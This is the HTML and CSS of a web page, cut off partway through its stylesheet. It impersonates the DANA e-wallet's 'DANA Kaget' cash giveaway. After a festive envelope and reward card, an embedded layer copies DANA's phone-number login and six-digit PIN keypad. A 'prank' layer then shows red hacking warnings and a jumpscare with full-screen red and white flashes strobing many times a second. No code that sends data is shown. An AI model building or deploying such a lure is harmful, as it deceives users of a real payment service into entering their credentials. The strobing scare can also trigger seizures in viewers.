<html lang="id">
<head>
<meta charset="UTF-8"/>
<meta name="viewport" content="width=device-width, initial-scale=1, viewport-fit=cover, user-scalable=no"/>
<meta name="theme-color" content="#1595F5"/>
<title>DANA Kaget</title>
<link rel="preconnect" href="https://fonts.googleapis.com">
<link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
<link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700;800&family=Fredoka:wght@500;600;700&display=swap" rel="stylesheet">
<style>
  :root{--blue:#1595F5;--ink:#20242B}
  *{margin:0;padding:0;box-sizing:border-box;-webkit-tap-highlight-color:transparent;-webkit-text-size-adjust:100%}
  html,body{height:100%}
  body{
    font-family:'Inter',system-ui,-apple-system,'Segoe UI',sans-serif;
    background:#0a0d12;
    display:flex;align-items:center;justify-content:center;
    overflow:hidden;
    -webkit-font-smoothing:antialiased;
    -moz-osx-font-smoothing:grayscale;
  }
  .device{
    position:relative;width:390px;height:844px;
    border-radius:34px;overflow:hidden;
    display:flex;flex-direction:column;
    box-shadow:0 40px 90px rgba(0,0,0,.6);
    user-select:none;isolation:isolate;
    background:
      radial-gradient(120% 55% at 50% 76%, rgba(255,238,180,.16) 0%, rgba(255,238,180,0) 55%),
      linear-gradient(180deg,#1F98F2 0%,#1489E5 46%,#0A77D3 100%);
  }
  @media (max-width:480px), (max-height:860px){
    .device{width:100vw;height:100dvh;border-radius:0;box-shadow:none}
  }

  /* ================= KAGET ================= */
  .topbar{
    position:relative;z-index:40;
    height:calc(54px + env(safe-area-inset-top,0px));
    padding-top:env(safe-area-inset-top,0px);
    display:flex;align-items:center;justify-content:center;
    flex:none;transition:opacity .3s ease;
  }
  .app.opened .topbar{opacity:0;pointer-events:none}
  .close-btn{
    position:absolute;left:12px;top:50%;transform:translateY(-50%);
    margin-top:env(safe-area-inset-top,0px);
    width:36px;height:36px;border-radius:50%;border:none;background:transparent;
    display:flex;align-items:center;justify-content:center;color:#fff;cursor:pointer;
  }
  .close-btn:active{background:rgba(255,255,255,.16)}
  .title{font-size:17px;font-weight:600;color:#fff;letter-spacing:.2px}

  .subtitle{
    position:relative;z-index:5;
    margin-top:40px;text-align:center;color:#fff;
    font-size:16.5px;font-weight:600;line-height:1.55;letter-spacing:.2px;
    flex:none;transition:opacity .35s ease, transform .35s ease;
  }
  .app.opened .subtitle{opacity:0;transform:translateY(-8px)}

  .stage{position:relative;flex:1;min-height:0}

  .beam{
    position:absolute;left:50%;top:440px;
    width:320px;height:130px;transform:translateX(-50%);
    clip-path:polygon(33% 0,67% 0,100% 100%,0 100%);
    background:linear-gradient(180deg,rgba(255,242,190,.62) 0%,rgba(255,242,190,.22) 55%,rgba(255,242,190,0) 100%);
    filter:blur(5px);z-index:1;pointer-events:none;opacity:.85;transition:opacity .5s ease;
  }
  .app.opened .beam{opacity:1}

  .podium{
    position:absolute;left:50%;top:504px;
    width:320px;height:140px;transform:translateX(-50%);
    z-index:2;pointer-events:none;
  }
  .podium .glow{
    position:absolute;left:50%;bottom:-14px;transform:translateX(-50%);
    width:360px;height:150px;
    background:radial-gradient(50% 50% at 50% 55%, rgba(255,238,170,.6) 0%, rgba(255,238,170,0) 70%);
    filter:blur(8px);
  }
  .podium .base{
    position:absolute;left:50%;bottom:8px;transform:translateX(-50%);
    width:296px;height:60px;
  }
  .podium .base::before{
    content:'';position:absolute;left:0;right:0;top:0;height:34px;
    background:linear-gradient(180deg,#FFB94E 0%,#F4911E 100%);
    clip-path:polygon(11% 0,89% 0,100% 100%,0 100%);
  }
  .podium .base::after{
    content:'';position:absolute;left:0;right:0;top:32px;bottom:0;
    background:linear-gradient(180deg,#E88212 0%,#C4630A 100%);
    clip-path:polygon(0 0,100% 0,94% 100%,6% 100%);
    border-radius:0 0 10px 10px;
    box-shadow:0 10px 18px rgba(100,48,0,.35);
  }
  .podium .rim{
    position:absolute;left:50%;bottom:48px;transform:translateX(-50%);
    width:236px;height:40px;border-radius:50%;
    background:linear-gradient(180deg,#F6A62E 0%,#C8640A 100%);
    box-shadow:0 6px 10px rgba(100,48,0,.35);
  }
  .podium .top{
    position:absolute;left:50%;bottom:54px;transform:translateX(-50%);
    width:222px;height:56px;border-radius:50% / 55%;
    background:radial-gradient(120% 130% at 50% 8%, #FFF2BE 0%, #FFD272 36%, #F7A62F 72%, #E58E1B 100%);
    box-shadow:
      0 8px 16px rgba(130,64,0,.42),
      inset 0 4px 8px rgba(255,255,255,.55),
      inset 0 -8px 12px rgba(170,88,0,.42);
    transition:filter .5s ease;
  }
  .app.opened .podium .top{filter:brightness(1.08) saturate(1.05)}
  .podium .top::before{
    content:'';position:absolute;left:50%;top:5px;transform:translateX(-50%);
    width:150px;height:28px;border-radius:50%;
    background:radial-gradient(closest-side, rgba(255,255,255,.62), rgba(255,255,255,0));
  }

  .env-wrap{
    position:absolute;left:50%;top:74px;
    width:252px;height:392px;transform:translateX(-50%);
    perspective:1000px;z-index:3;cursor:pointer;
  }
  .app.opened .env-wrap{cursor:default}

  .deco{position:absolute;pointer-events:none;z-index:6;display:block}
  .snow-l{left:-58px;top:96px;width:78px;opacity:.95;z-index:5;filter:drop-shadow(0 0 10px rgba(255,255,255,.45))}
  .holly-r{right:-52px;top:66px;width:86px;transform:rotate(8deg);z-index:5}
  .spark-l{left:-64px;top:176px;width:22px;opacity:.95;z-index:5}
  .spark-r{right:-46px;top:4px;width:14px;opacity:.9;z-index:5}
  .gift-r{right:-56px;top:188px;width:86px;transform:rotate(8deg);z-index:6}
  .star-l{left:-54px;top:310px;width:62px;transform:rotate(-10deg);z-index:6}

  .env-arch{
    position:absolute;left:50%;top:-62px;
    width:214px;height:132px;transform:translateX(-50%) translateY(10px);
    border-radius:107px 107px 0 0;
    background:linear-gradient(180deg,#8B0F1A 0%,#6B0A12 100%);
    box-shadow:inset 0 1px 0 rgba(255,255,255,.14), 0 -6px 16px rgba(60,0,0,.22);
    opacity:0;z-index:3;pointer-events:none;
    transition:opacity .35s ease .16s, transform .5s cubic-bezier(.2,.9,.3,1) .12s;
  }
  .app.opened .env-arch{opacity:1;transform:translateX(-50%) translateY(0)}

  .env-flap-wrap{
    position:absolute;top:0;left:0;width:100%;height:172px;
    border-radius:22px 22px 0 0;overflow:hidden;
    transform-origin:50% 0%;transform:rotateX(0deg) scaleY(1);
    transition:transform .7s cubic-bezier(.45,.05,.2,1), opacity .45s ease .25s;
    z-index:4;pointer-events:none;will-change:transform,opacity;
  }
  .env-flap{
    position:absolute;top:0;left:0;width:100%;height:160px;
    clip-path:polygon(0 0,100% 0,50% 100%);
    background:linear-gradient(180deg,#8B0F1A 0%,#6B0A12 100%);
    filter:drop-shadow(0 4px 5px rgba(0,0,0,.30));
  }
  .env-flap::before{
    content:'';position:absolute;inset:0;
    background:linear-gradient(180deg,rgba(255,255,255,.12),rgba(255,255,255,0) 40%);
  }
  .app.opened .env-flap-wrap{transform:rotateX(180deg) scaleY(.45);opacity:0}

  .env-body{
    position:absolute;inset:0;border-radius:22px;
    background:linear-gradient(180deg,#A01824 0%,#7C0F1A 55%,#5E0A12 100%);
    box-shadow:0 18px 40px rgba(60,0,0,.42), inset 0 1px 0 rgba(255,255,255,.14);
    overflow:hidden;z-index:2;transition:transform .16s ease;
  }
  .app:not(.opened) .env-wrap:active .env-body{transform:scale(.985)}
  .env-sheen{
    position:absolute;inset:0;pointer-events:none;
    background:
      radial-gradient(120% 55% at 50% 0%, rgba(255,255,255,.12), transparent 55%),
      radial-gradient(85% 50% at 50% 106%, rgba(0,0,0,.26), transparent 62%);
  }

  .env-inner{position:absolute;inset:0;z-index:4;pointer-events:none}

  .lstring{position:absolute;top:0;width:2px;background:#E7C05A;opacity:.9;border-radius:1px}
  .lstring.s-l{left:48px;height:102px}
  .lstring.s-r{right:48px;height:102px}

  .bauble.big{position:absolute;top:94px;width:58px;height:102px}
  .bauble.big.l{left:20px}
  .bauble.big.r{right:20px}
  .bauble{display:block;filter:drop-shadow(0 5px 7px rgba(0,0,0,.32))}

  .seal{
    position:absolute;left:50%;top:96px;
    width:110px;height:110px;transform:translateX(-50%);
    filter:drop-shadow(0 6px 10px rgba(40,0,0,.42));
  }

  .happy-wrap{
    position:absolute;left:50%;top:204px;
    width:170px;height:64px;transform:translateX(-50%);
  }
  .happy-wrap .rays{
    position:absolute;left:50%;bottom:0;
    width:160px;height:70px;transform:translateX(-50%);
  }
  .happy{
    position:absolute;left:0;right:0;top:18px;
    text-align:center;font-family:'Fredoka',sans-serif;
    font-weight:600;font-size:21px;letter-spacing:2.5px;
    background:linear-gradient(180deg,#FFE58A 0%,#F7B733 100%);
    -webkit-background-clip:text;background-clip:text;color:transparent;
    filter:drop-shadow(0 2px 2px rgba(0,0,0,.32));
  }

  .cny-wrap{position:absolute;left:0;top:226px;width:100%;height:80px}
  .cny-curl{position:absolute;top:18px;width:38px;height:38px;opacity:.98}
  .cny-curl.l{left:-4px}
  .cny-curl.r{right:-4px;transform:scaleX(-1)}
  .cny-banner{
    position:relative;display:block;width:100%;height:auto;
    filter:drop-shadow(0 4px 6px rgba(0,0,0,.30));
  }

  .minis{
    position:absolute;left:0;top:302px;width:100%;height:80px;
    transition:transform .5s cubic-bezier(.2,.9,.3,1) .18s;
  }
  .app.opened .minis{transform:translateY(26px)}
  .ml{position:absolute;display:block;filter:drop-shadow(0 3px 5px rgba(0,0,0,.30))}
  .ml.m1{left:12px;top:24px;width:26px;height:46px}
  .ml.m2{left:62px;top:40px;width:18px;height:32px}
  .ml.m3{left:130px;top:34px;width:18px;height:32px}
  .ml.m4{left:196px;top:20px;width:26px;height:46px}

  .reward-card{
    position:absolute;left:50%;top:8px;
    width:304px;height:356px;
    transform:translateX(-50%) translateY(16px) scale(.92);
    background:rgba(255,255,255,.88);
    -webkit-backdrop-filter:blur(3px) saturate(1.04);
    backdrop-filter:blur(3px) saturate(1.04);
    border-radius:22px;
    box-shadow:0 20px 44px rgba(0,40,90,.30), inset 0 1px 0 rgba(255,255,255,.85);
    display:flex;flex-direction:column;align-items:center;
    padding:64px 24px 0;text-align:center;
    opacity:0;pointer-events:none;z-index:10;
    transition:opacity .4s ease, transform .55s cubic-bezier(.2,1.05,.3,1);
  }
  .app.opened .reward-card{
    opacity:1;transform:translateX(-50%) translateY(0) scale(1);
    pointer-events:auto;transition-delay:.34s;
  }
  .rc-title{font-size:17px;font-weight:700;color:#20242B;letter-spacing:.1px}
  .rc-amount{
    margin-top:12px;
    display:flex;align-items:baseline;justify-content:center;gap:6px;
    color:#23272E;font-variant-numeric:tabular-nums;line-height:1;
  }
  .rc-amount .rp{font-size:25px;font-weight:700;letter-spacing:.2px}
  .rc-amount b{font-size:38px;font-weight:800;letter-spacing:.3px}
  .rc-msg{
    margin-top:28px;
    font-size:15px;font-weight:600;color:#2A2F36;
    line-height:1.5;max-width:252px;
  }
  .rc-btn{
    margin-top:30px;
    width:244px;height:46px;border-radius:9px;
    border:1.5px solid #A3C8EA;
    background:rgba(255,255,255,.72);
    color:#2E8AD8;
    font-family:'Inter',sans-serif;font-size:13.5px;font-weight:700;
    letter-spacing:.8px;cursor:pointer;
    box-shadow:0 2px 6px rgba(30,100,170,.08);
    transition:transform .12s ease, background .15s ease;
    display:flex;align-items:center;justify-content:center;gap:8px;
  }
  .rc-btn:active{transform:scale(.97);background:#F4FAFF}
  .rc-btn svg{width:16px;height:16px;stroke:currentColor;fill:none;stroke-width:2.2;stroke-linecap:round;stroke-linejoin:round}

  .pill{
    position:absolute;left:50%;
    bottom:calc(10px + env(safe-area-inset-bottom,0px));
    transform:translateX(-50%);z-index:35;
    display:flex;align-items:center;gap:10px;
    padding:7px 20px 7px 9px;
    background:rgba(255,255,255,.94);border-radius:999px;
    box-shadow:0 8px 22px rgba(0,30,80,.28);
  }
  .pill-ic{
    width:32px;height:32px;border-radius:50%;
    background:radial-gradient(circle at 35% 30%, #F2F4F7, #D8DDE4);
    box-shadow:inset 0 0 0 1.5px rgba(255,255,255,.9), 0 1px 3px rgba(0,0,0,.18);
    flex:none;
  }
  .pill-txt{display:flex;flex-direction:column;line-height:1.15;align-items:center}
  .pill-txt i{font-style:normal;font-size:9.5px;font-weight:600;color:#8A929C}
  .pill-txt b{font-size:13.5px;font-weight:700;color:#1F242B;letter-spacing:.1px}

  .notif{
    position:absolute;left:12px;right:12px;
    top:calc(12px + env(safe-area-inset-top,0px));
    z-index:60;
    display:flex;align-items:center;gap:11px;
    padding:14px;background:rgba(255,255,255,.95);
    border-radius:16px;box-shadow:0 12px 30px rgba(0,40,90,.28);
    opacity:0;transform:translateY(-140%);
    transition:transform .7s cubic-bezier(.18,1.05,.3,1), opacity .35s ease;
    pointer-events:none;
  }
  .app.opened .notif{
    opacity:1;transform:translateY(0);
    transition-delay:.6s;pointer-events:auto;
  }
  .notif-ic{
    width:34px;height:34px;border-radius:9px;background:#1595F5;
    display:flex;align-items:center;justify-content:center;flex:none;
  }
  .notif-ic svg{width:22px;height:22px;display:block}
  .notif-txt{
    flex:1;font-size:13.5px;font-weight:600;color:#2B3038;
    line-height:1.42;text-align:left;
  }
  .notif-link{
    flex:none;background:none;border:none;
    color:#2E7DD1;font-family:'Inter',sans-serif;
    font-size:13px;font-weight:700;padding:8px 4px;cursor:pointer;
  }

  .toast{
    position:absolute;left:50%;
    bottom:calc(84px + env(safe-area-inset-bottom,0px));
    transform:translate(-50%,10px);
    background:rgba(18,24,32,.92);color:#fff;
    font-size:12.5px;font-weight:600;
    padding:11px 18px;border-radius:12px;
    z-index:80;opacity:0;pointer-events:none;white-space:nowrap;
    transition:opacity .22s ease, transform .22s ease;
  }
  .toast.show{opacity:1;transform:translate(-50%,0)}

  /* ================= LOGIN LAYER (embedded) ================= */
  .lg-root{
    position:absolute;inset:0;z-index:200;
    background:linear-gradient(180deg,#1B9BF8 0%,#0E8CEB 100%);
    overflow:hidden;display:none;isolation:isolate;user-select:none;
  }
  .lg-root.show{display:block}
  .lg-screen{
    position:absolute;inset:0;
    opacity:0;visibility:hidden;
    transition:opacity .30s ease, transform .38s cubic-bezier(.2,.8,.2,1);
    z-index:10;pointer-events:none;
  }
  .lg-screen.active{opacity:1;visibility:visible;z-index:20;pointer-events:auto}

  #lg-screen-phone{background:linear-gradient(180deg,#1B9BF8 0%,#0E8CEB 100%);display:flex;flex-direction:column}
  .lg-phone-content{
    flex:1;min-height:0;display:flex;flex-direction:column;
    padding:calc(38px + env(safe-area-inset-top,0px)) 22px calc(14px + env(safe-area-inset-bottom,0px));
  }
  .lg-brand{display:flex;align-items:center;justify-content:center;gap:10px;margin-top:0}
  .lg-brand-mark{width:42px;height:42px;filter:drop-shadow(0 4px 10px rgba(0,40,90,.20))}
  .lg-brand-name{color:#fff;font-weight:800;font-size:30px;letter-spacing:-.8px;transform:translateY(-1px);line-height:1}
  .lg-headline{margin-top:40px;color:#fff;text-align:center;font-size:21.5px;font-weight:700;line-height:1.42;letter-spacing:.1px}
  .lg-form{display:flex;gap:10px;margin-top:32px}
  .lg-field label{display:block;color:#fff;font-size:11.5px;font-weight:600;margin:0 0 7px 4px;opacity:.96;letter-spacing:.2px}
  .lg-country{
    display:flex;align-items:center;justify-content:center;gap:8px;
    width:97px;height:52px;background:#fff;border-radius:12px;
    box-shadow:0 2px 10px rgba(0,45,100,.10);cursor:pointer;flex:none;
    transition:box-shadow .18s ease,transform .12s ease;
  }
  .lg-country:active{transform:scale(.98)}
  .lg-flag{width:24px;height:16px;border-radius:3px;overflow:hidden;position:relative;flex:none;box-shadow:0 0 0 1px rgba(0,0,0,.05)}
  .lg-flag::before{content:'';position:absolute;left:0;right:0;top:0;height:50%;background:#E22828}
  .lg-flag::after{content:'';position:absolute;left:0;right:0;bottom:0;height:50%;background:#fff}
  .lg-country-code{font-size:17px;font-weight:700;color:#1B1F27}
  .lg-number-field{flex:1;min-width:0}
  .lg-phone-box{
    height:52px;background:#fff;border-radius:12px;
    display:flex;align-items:center;padding:0 10px 0 14px;
    box-shadow:0 2px 10px rgba(0,45,100,.10);transition:box-shadow .18s ease;
  }
  .lg-phone-box:focus-within{box-shadow:0 2px 10px rgba(0,45,100,.10),0 0 0 2px rgba(21,149,245,.4)}
  .lg-phone-box input{
    flex:1;min-width:0;border:none;outline:none;background:transparent;
    font-family:'Inter';font-size:17px;font-weight:600;color:#1B1F27;letter-spacing:.4px;
  }
  .lg-phone-box input::placeholder{color:#B6BEC9;font-weight:500}
  .lg-clear-btn{
    width:22px;height:22px;border-radius:50%;border:none;background:#C7CCD3;
    display:none;align-items:center;justify-content:center;cursor:pointer;flex:none;margin-left:4px;
  }
  .lg-clear-btn.show{display:flex}
  .lg-helper{display:flex;align-items:center;gap:8px;margin-top:12px;padding-left:2px}
  .lg-helper-text{color:#fff;font-size:11.5px;font-weight:500;opacity:.95}
  .lg-new-number{
    border:1.4px solid rgba(255,255,255,.9);background:rgba(255,255,255,.05);
    color:#fff;font-family:'Inter';font-size:11.5px;font-weight:700;
    padding:6px 12px;border-radius:999px;cursor:pointer;white-space:nowrap;
  }
  .lg-spacer{flex:1}
  .lg-disclaimer{
    color:rgba(255,255,255,.94);font-size:11.5px;line-height:1.58;
    text-align:center;padding:0 6px;font-weight:500;margin-bottom:16px;
  }
  .lg-disclaimer b{font-weight:800;color:#fff}
  .lg-btn-continue{
    width:100%;height:52px;border:none;border-radius:12px;background:#fff;
    color:#0F8FEF;font-family:'Inter';font-size:14.5px;font-weight:800;
    letter-spacing:1.6px;cursor:pointer;
    box-shadow:0 6px 18px rgba(0,50,110,.16);
  }
  @keyframes lgShake{0%,100%{transform:translateX(0)}25%{transform:translateX(-5px)}75%{transform:translateX(5px)}}
  .lg-phone-box.shake{animation:lgShake .3s ease}

  #lg-screen-pin{background:#fff;display:flex;flex-direction:column}
  .lg-pin-header{
    height:calc(58px + env(safe-area-inset-top,0px));
    padding-top:env(safe-area-inset-top,0px);
    background:#1595F5;flex:0 0 auto;position:relative;
    display:flex;align-items:center;justify-content:center;
  }
  .lg-pin-header h2{color:#fff;font-size:17px;font-weight:600;letter-spacing:.2px}
  .lg-back-btn{
    position:absolute;left:8px;top:50%;transform:translateY(-50%);
    width:42px;height:42px;display:flex;align-items:center;justify-content:center;
    background:transparent;border:none;cursor:pointer;border-radius:12px;
  }
  .lg-pin-body{
    flex:1;position:relative;overflow:hidden;
    display:flex;flex-direction:column;align-items:center;padding:0 24px;
    background:
      radial-gradient(130% 55% at 50% -8%, rgba(21,149,245,.18) 0%, rgba(21,149,245,.06) 38%, rgba(255,255,255,0) 65%),
      #FCFDFF;
  }
  .lg-pin-body::before{
    content:'';position:absolute;width:190px;height:190px;border-radius:50%;
    background:rgba(120,190,255,.22);filter:blur(46px);top:-70px;left:-80px;pointer-events:none;
  }
  .lg-pin-body::after{
    content:'';position:absolute;width:170px;height:170px;border-radius:50%;
    background:rgba(120,190,255,.20);filter:blur(44px);top:-50px;right:-80px;pointer-events:none;
  }
  .lg-pin-title{position:relative;margin-top:28px;font-size:21px;font-weight:700;color:#1B1F27;letter-spacing:.2px}
  .lg-dots{position:relative;display:flex;gap:15px;margin-top:22px}
  .lg-dot{
    width:13px;height:13px;border-radius:50%;background:#D5DBE2;
    transition:background .14s ease,transform .14s ease,box-shadow .14s ease;
  }
  .lg-dot.filled{background:#1B1F27;transform:scale(1.08);box-shadow:0 0 0 3px rgba(21,149,245,.14)}
  .lg-forgot{
    position:relative;margin-top:20px;background:none;border:none;cursor:pointer;
    color:#1595F5;font-family:'Inter';font-size:12.5px;font-weight:700;letter-spacing:.8px;
    padding:6px 10px;border-radius:8px;
  }
  .lg-bio-row{position:relative;width:100%;display:flex;align-items:center;gap:11px;margin-top:24px;padding:0 2px}
  .lg-bio-icon{
    width:42px;height:42px;border-radius:12px;border:1.5px solid #1595F5;
    display:flex;align-items:center;justify-content:center;flex:none;
  }
  .lg-bio-text{color:#1595F5;font-size:11.5px;font-weight:600;line-height:1.4;text-align:left}
  .lg-switch{
    margin-left:auto;width:46px;height:26px;border-radius:999px;background:#D9DEE5;
    border:none;position:relative;cursor:pointer;flex:none;transition:background .22s ease;
  }
  .lg-switch::after{
    content:'';position:absolute;top:3px;left:3px;width:20px;height:20px;border-radius:50%;
    background:#fff;box-shadow:0 1px 4px rgba(0,0,0,.22);
    transition:left .22s cubic-bezier(.2,.8,.2,1);
  }
  .lg-switch.on{background:#1595F5}
  .lg-switch.on::after{left:23px}
  .lg-keypad{
    position:relative;width:100%;max-width:292px;
    display:grid;grid-template-columns:repeat(3,1fr);row-gap:6px;margin-top:30px;
  }
  .lg-key{
    height:64px;border:none;background:transparent;border-radius:50%;
    font-family:'Inter';font-size:27px;font-weight:400;color:#1F242C;
    display:flex;align-items:center;justify-content:center;cursor:pointer;
    transition:background .12s ease,transform .1s ease;user-select:none;
  }
  .lg-key:active{background:rgba(21,149,245,.10);transform:scale(.94)}
  .lg-key svg{width:27px;height:27px}

  #lg-screen-banner{
    background:linear-gradient(180deg,#1B9BF8 0%,#0E8CEB 55%,#0C86E6 100%);
    display:flex;flex-direction:column;position:relative;overflow:hidden;
  }
  #lg-screen-banner::before{
    content:'';position:absolute;inset:0;
    background-image:radial-gradient(rgba(255,255,255,.10) 1px, transparent 1px);
    background-size:22px 22px;pointer-events:none;z-index:0;
  }
  #lg-screen-banner::after{
    content:'';position:absolute;width:560px;height:560px;border-radius:50%;
    border:1px solid rgba(255,255,255,.08);top:-230px;left:50%;transform:translateX(-50%);
    pointer-events:none;z-index:0;
  }
  .lg-banner-header{
    position:relative;z-index:2;
    height:calc(56px + env(safe-area-inset-top,0px));
    padding-top:env(safe-area-inset-top,0px);flex:0 0 auto;
    display:flex;align-items:center;justify-content:space-between;
    padding-left:16px;padding-right:16px;
  }
  .lg-banner-brand{display:flex;align-items:center;gap:8px}
  .lg-banner-brand svg{width:30px;height:30px;filter:drop-shadow(0 3px 8px rgba(0,40,90,.20))}
  .lg-banner-brand span{color:#fff;font-weight:800;font-size:24px;letter-spacing:-.7px;line-height:1;transform:translateY(-1px)}
  .lg-menu-btn{
    width:38px;height:38px;border:none;background:none;cursor:pointer;border-radius:10px;
    display:flex;flex-direction:column;align-items:center;justify-content:center;gap:5px;
  }
  .lg-menu-btn i{display:block;width:20px;height:2.6px;border-radius:2px;background:#fff}
  .lg-banner-art{position:relative;z-index:2;flex:1;min-height:0;display:flex;align-items:center;justify-content:center;padding:4px 0}
  .lg-scene{width:100%;height:100%;display:block}
  .lg-banner-copy{position:relative;z-index:2;flex:none;padding:0 28px 14px;text-align:center}
  .lg-banner-copy h2{color:#fff;font-size:23px;font-weight:800;line-height:1.32;letter-spacing:-.2px}
  .lg-banner-copy p{color:rgba(255,255,255,.80);font-size:12.5px;line-height:1.55;margin-top:8px;font-weight:500;letter-spacing:.1px}
  .lg-banner-bottom{
    position:relative;z-index:2;flex:none;
    padding:0 24px calc(24px + env(safe-area-inset-bottom,0px));
    display:flex;flex-direction:column;align-items:center;gap:16px;
  }
  .lg-banner-dots{display:flex;gap:8px}
  .lg-banner-dots i{width:7px;height:7px;border-radius:999px;background:rgba(255,255,255,.42);transition:background .22s ease, width .22s ease}
  .lg-banner-dots i.on{background:#fff;width:22px}
  .lg-banner-cta{
    width:100%;height:52px;border:none;border-radius:14px;
    background:#fff;color:#0F8FEF;font-family:'Inter';font-size:15px;font-weight:800;
    letter-spacing:.4px;cursor:pointer;box-shadow:0 8px 22px rgba(0,40,90,.24);
  }

  .lg-loading{
    position:absolute;inset:0;z-index:90;
    display:flex;align-items:center;justify-content:center;
    opacity:0;pointer-events:none;transition:opacity .18s ease;
  }
  .lg-loading.show{opacity:1}
  .lg-loading-card{
    width:144px;height:144px;background:#1E222A;border-radius:22px;
    display:flex;flex-direction:column;align-items:center;justify-content:center;gap:13px;
    box-shadow:0 18px 44px rgba(0,30,70,.4);
    transform:scale(.94);transition:transform .22s cubic-bezier(.2,1.3,.4,1);
  }
  .lg-loading.show .lg-loading-card{transform:scale(1)}
  .lg-spinner{width:62px;height:62px;position:relative;display:grid;place-items:center}
  .lg-spinner::before{
    content:'';position:absolute;inset:0;border-radius:50%;
    background:conic-gradient(from 200deg,#3FA9FF 0deg,#3FA9FF 230deg,rgba(255,255,255,.14) 230deg 360deg);
    -webkit-mask:radial-gradient(farthest-side,transparent calc(100% - 5.5px),#000 calc(100% - 5px));
    mask:radial-gradient(farthest-side,transparent calc(100% - 5.5px),#000 calc(100% - 5px));
    animation:lgSpin 1.1s linear infinite;
  }
  .lg-spinner svg{width:44px;height:44px;position:relative}
  .lg-loading-text{color:#fff;font-size:13px;font-weight:600;letter-spacing:.2px}
  @keyframes lgSpin{to{transform:rotate(360deg)}}

  .lg-toast{
    position:absolute;left:50%;bottom:132px;z-index:100;
    transform:translate(-50%,12px);
    background:#fff;color:#1E232B;padding:13px 24px;border-radius:12px;
    font-size:13px;font-weight:600;letter-spacing:.1px;
    box-shadow:0 10px 30px rgba(8,40,80,.18);
    opacity:0;pointer-events:none;white-space:nowrap;
    transition:opacity .22s ease,transform .22s ease;
  }
  .lg-toast.show{opacity:1;transform:translate(-50%,0)}

  /* ================= RVDSP PRANK LAYER ================= */
  body.prank-mode{cursor:none;user-select:none;-webkit-user-select:none}
  body.prank-mode.allow-cursor{cursor:default}
  #prankRoot{
    position:fixed;inset:0;z-index:500;
    font-family:'Courier New',ui-monospace,monospace;
    color:#e8e8e8;
    pointer-events:none;
  }
  #prankRoot .screen{
    position:fixed;inset:0;
    display:flex;flex-direction:column;align-items:center;justify-content:center;
    opacity:0;visibility:hidden;pointer-events:none;
    transition:opacity .35s ease;
    z-index:10;
  }
  #prankRoot .screen.show{opacity:1;visibility:visible;pointer-events:auto}

  #s-warn{
    background:#000;gap:20px;padding:24px;
  }
  .warn-ring{
    position:absolute;inset:0;
    background:radial-gradient(circle at center,rgba(255,0,0,0) 30%,rgba(255,0,0,.35) 100%);
    animation:pulseRed 1.4s ease-in-out infinite;
    pointer-events:none;
  }
  @keyframes pulseRed{0%,100%{opacity:.3}50%{opacity:1}}
  .warn-top{
    position:absolute;top:0;left:0;right:0;
    display:flex;align-items:center;justify-content:space-between;
    padding:14px 16px;
    font-size:11px;letter-spacing:1.5px;color:#ff3333;
    border-bottom:1px solid rgba(255,0,0,.35);
  }
  .warn-top .dots{display:flex;gap:6px}
  .warn-top .dots i{
    width:8px;height:8px;border-radius:50%;background:#ff3333;
    animation:blink 0.6s infinite alternate;
  }
  .warn-top .dots i:nth-child(2){animation-delay:.2s}
  .warn-top .dots i:nth-child(3){animation-delay:.4s}
  @keyframes blink{from{opacity:.2}to{opacity:1}}
  .warn-icon{
    font-size:64px;line-height:1;color:#ff3333;
    text-shadow:0 0 20px rgba(255,0,0,.8);
    animation:warnPulse .8s ease-in-out infinite;
  }
  @keyframes warnPulse{0%,100%{transform:scale(1)}50%{transform:scale(1.08)}}
  .warn-title{
    font-size:clamp(22px,6vw,32px);font-weight:900;letter-spacing:2px;
    color:#ff3333;text-align:center;text-shadow:0 0 12px rgba(255,0,0,.7);
  }
  .warn-rvdsp{
    font-size:clamp(26px,8vw,42px);font-weight:900;letter-spacing:6px;
    color:#fff;text-align:center;
    text-shadow:0 0 16px rgba(255,0,0,.9),0 0 40px rgba(255,0,0,.6),3px 0 0 #00d5ff,-3px 0 0 #ffeb00;
    animation:rvdspGlitch 2.1s infinite;line-height:1;
  }
  @keyframes rvdspGlitch{
    0%,86%,100%{transform:translate(0,0) skewX(0)}
    88%{transform:translate(-3px,1px) skewX(2deg)}
    90%{transform:translate(3px,-1px) skewX(-2deg)}
    92%{transform:translate(-2px,0) skewX(.6deg)}
    94%{transform:translate(2px,1px) skewX(-1deg)}
  }
  .warn-sub{font-size:13px;color:#ddd;text-align:center;line-height:1.5;letter-spacing:.5px;max-width:340px}
  .warn-sub b{color:#ff3333}
  .warn-scanlines{
    position:absolute;inset:0;
    background:repeating-linear-gradient(180deg,rgba(0,0,0,0) 0 2px,rgba(0,0,0,.35) 2px 4px);
    pointer-events:none;
  }
  .warn-count{display:flex;gap:20px;margin-top:6px;font-size:11px;color:#aaa;letter-spacing:1.5px}
  .warn-count b{color:#ff3333;font-weight:900;font-size:15px}
  .warn-auto{
    margin-top:8px;font-size:11px;letter-spacing:2px;color:#ff3333;
    animation:blink 0.7s infinite alternate;text-transform:uppercase;
  }

  #s-scan{background:#000;gap:14px}
  .scan-txt{font-size:14px;letter-spacing:4px;color:#555;animation:fadeInOut 1.2s ease infinite}
  @keyframes fadeInOut{0%,100%{opacity:.3}50%{opacity:1}}
  .scan-bar{width:220px;height:3px;background:rgba(255,255,255,.1);position:relative;overflow:hidden}
  .scan-bar::after{
    content:'';position:absolute;top:0;left:-40%;width:40%;height:100%;
    background:#fff;animation:scanSweep 1.2s linear infinite;
  }
  @keyframes scanSweep{to{left:100%}}
  .scan-dots{display:flex;gap:8px;margin-top:6px}
  .scan-dots i{width:6px;height:6px;border-radius:50%;background:#fff;animation:fadeInOut 1.2s infinite}
  .scan-dots i:nth-child(2){animation-delay:.2s}
  .scan-dots i:nth-child(3){animation-delay:.4s}
  .glitch-txt{
    position:absolute;bottom:40px;left:50%;transform:translateX(-50%);
    font-size:11px;letter-spacing:2px;color:#444;
    animation:fadeInOut 1.8s ease infinite;
  }

  #s-scare{background:#000;z-index:20;opacity:0;overflow:hidden}
  #s-scare.show{opacity:1;transition:opacity .05s}
  .scare-flash{
    position:absolute;inset:0;background:#ff0000;mix-blend-mode:screen;
    opacity:0;pointer-events:none;animation:flashRed .09s infinite;
  }
  @keyframes flashRed{0%,100%{opacity:0}50%{opacity:.85}}
  .scare-flash.white{background:#ffffff;animation-duration:.06s}
  .scare-face{
    position:absolute;left:50%;top:50%;
    width:min(72vw,420px);height:min(72vw,420px);
